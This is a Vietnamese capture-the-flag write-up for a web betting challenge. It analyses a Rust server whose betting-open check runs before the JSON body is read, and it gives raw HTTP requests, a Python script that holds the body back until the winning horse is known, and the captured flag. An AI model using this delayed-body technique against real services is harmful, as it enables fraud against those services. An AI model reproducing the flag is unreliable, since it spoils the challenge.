# Web Horseracing — TOCTOU qua request body bị trì hoãn

## Tóm tắt

Mục tiêu của challenge là đạt ít nhất `500` điểm. Khi đủ điểm, endpoint
`/api/state` trả flag trong trường `vip`.

Lỗi nằm ở việc server kiểm tra thời điểm được phép đặt cược **trước** khi đọc
body JSON chứa lựa chọn cược. Ta gửi header của request lúc cược còn mở, giữ
body lại, chờ race bắt đầu để biết favorite, rồi mới gửi body.

## Phân tích source

State của server là global:

```rust
struct AppState {
    race_number: u64,
    timer: usize,
    horses: [f32; 16],
    favorite: usize,
    user_points: u64,
    user_bet: Option<(usize, u64)>,
}
```

Mọi client dùng chung `user_points` và `user_bet`; không có session hay cookie
riêng cho người chơi.

Trong `race_loop`, race có giai đoạn chuẩn bị 30 giây:

```rust
else if state.timer == 30 {
    state.favorite = rand::random_range(0..=15);
}
```

Sau giây 30, ngựa favorite chạy nhanh gấp đôi:

```rust
let base = rand::random_range(0.0..=3.0);
let speed = if h == state.favorite {
    base * 2.0
} else {
    base
};
state.horses[h] += speed;
```

Vì vậy ngựa thường tăng tối đa `3` mỗi tick, còn favorite tăng tối đa `6`.
Endpoint `/api/state` công khai mảng `horses`, nên có thể nhận diện favorite
khi thấy một ngựa tăng hơn `3` trong đúng một tick.

## Lỗ hổng

Route đặt cược gắn middleware `betting_open`:

```rust
async fn betting_open(...) -> Result<Response, (StatusCode, String)> {
    if state.read().await.timer >= 30 {
        return Err((StatusCode::BAD_REQUEST, "Race already started".to_string()));
    }

    Ok(next.run(request).await)
}
```

Sau khi middleware cho qua, handler mới parse JSON body:

```rust
async fn bet(
    State(state): State<SharedState>,
    Json(bet_request): Json<BetRequest>,
) -> Result<StatusCode, (StatusCode, String)> {
```

Đây là TOCTOU (time-of-check to time-of-use):

1. Middleware kiểm tra `timer < 30` tại thời điểm request đến.
2. Handler chờ body JSON.
3. Trong lúc handler chờ, state thay đổi: race bắt đầu và favorite lộ qua
   vị trí ngựa.
4. Khi body đến, handler không kiểm tra lại `timer`.

## Khai thác thủ công

Khi `timer` khoảng `20–25`, gửi riêng header sau và giữ TCP connection mở:

```http
POST /api/bet HTTP/1.1
Host: 127.0.0.1:8080
Content-Type: application/json
Content-Length: 128
Connection: close

```

Server thấy `Content-Length: 128` nên chờ 128 byte body. Tuy nhiên middleware
đã chạy và cho request qua vì timer lúc đó nhỏ hơn 30.

Trong lúc giữ connection, poll bằng Burp Repeater:

```http
GET /api/state HTTP/1.1
Host: 127.0.0.1:8080
```

Khi `timer >= 32`, so sánh hai JSON liên tiếp:

```text
delta[i] = horses_now[i] - horses_previous[i]
```

Nếu `delta[i] > 3`, index `i` là favorite. Chú ý API dùng index `0–15`, còn
UI hiển thị ngựa `1–16`; "Horse 3" trên UI tương ứng `horse: 2` trong JSON.

Sau đó gửi body, cộng whitespace để đủ 128 byte:

```json
{"horse":2,"amount":20}
```

Handler vẫn chấp nhận vì không kiểm tra lại race đã bắt đầu hay chưa.

## Script tối giản

```python
import http.client
import json

HOST, PORT = "127.0.0.1", 8080
BODY_SIZE = 128

conn = http.client.HTTPConnection(HOST, PORT)
conn.putrequest("POST", "/api/bet")
conn.putheader("Host", f"{HOST}:{PORT}")
conn.putheader("Content-Type", "application/json")
conn.putheader("Content-Length", str(BODY_SIZE))
conn.putheader("Connection", "close")
conn.endheaders()

print("Header đã gửi; quan sát favorite rồi nhập: horse amount")
horse, amount = map(int, input("> ").split())

body = json.dumps(
    {"horse": horse, "amount": amount},
    separators=(",", ":"),
).encode()

conn.send(body + b" " * (BODY_SIZE - len(body)))
response = conn.getresponse()
print(response.status, response.read().decode())
conn.close()
```

Chạy script khi timer còn nhỏ hơn 30. Script gửi header xong sẽ dừng tại
`input()`. Quan sát favorite bằng Burp, sau đó nhập index favorite và toàn bộ
điểm hiện có, ví dụ `2 20`.

## Tăng điểm và lấy flag

Khi cược thắng, server cộng `bet_amount * 2` sau khi đã trừ tiền cược lúc đặt
cược. Vì vậy cược all-in sẽ nhân đôi số điểm:

```text
10 -> 20 -> 40 -> 80 -> 160 -> 320 -> 640
```

Sau mỗi lượt, đợi race mới rồi lặp lại. Nếu instance có người khác cùng chơi,
state global có thể làm xuất hiện lỗi `You have already placed a bet`; chỉ cần
đợi race tiếp theo.

Khi `user_points >= 500`, gọi `/api/state` và nhận flag trong `vip`.

## Flag

```text
PP{h0ld_y0ur_byt3s_n0t_y0ur_h0rs3s::6ILD9IUOmFcD}
```
